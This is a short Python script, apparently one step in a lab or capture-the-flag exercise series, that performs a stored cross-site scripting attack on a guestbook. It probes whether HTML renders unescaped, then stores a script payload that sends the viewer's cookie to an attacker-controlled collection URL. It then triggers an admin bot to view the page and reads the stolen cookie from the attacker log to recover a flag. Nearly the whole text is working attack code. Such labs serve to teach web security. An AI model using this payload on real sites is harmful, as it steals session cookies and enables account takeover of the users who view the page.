"""11 Stored XSS: payload saved in the guestbook, executed when the admin views it."""
import requests
from common import BASE, ATTACKER, step, show, admin_bot, wait_for_log, reset_attacker, find_flag, done

reset_attacker()
requests.post(f"{BASE}/guestbook/clear")

step("Probe: store harmless HTML and see if it renders as markup")
requests.post(f"{BASE}/guestbook", data={"msg": "<b>zq1</b>"})
page = requests.get(f"{BASE}/guestbook").text
show("stored", page[page.find("<ul>"):page.find("</ul>") + 5])

step("<b> came back unescaped -> store a script that sends the cookie out")
payload = f"<script>new Image().src='{ATTACKER}/collect?c='+encodeURIComponent(document.cookie)</script>"
requests.post(f"{BASE}/guestbook", data={"msg": payload})

step("Trigger the admin bot to view the guestbook")
show("bot", admin_bot("11", f"{BASE}/guestbook"))
hit = wait_for_log(lambda e: "c" in e["args"])
show("exfil", hit)
done(find_flag(str(hit)))
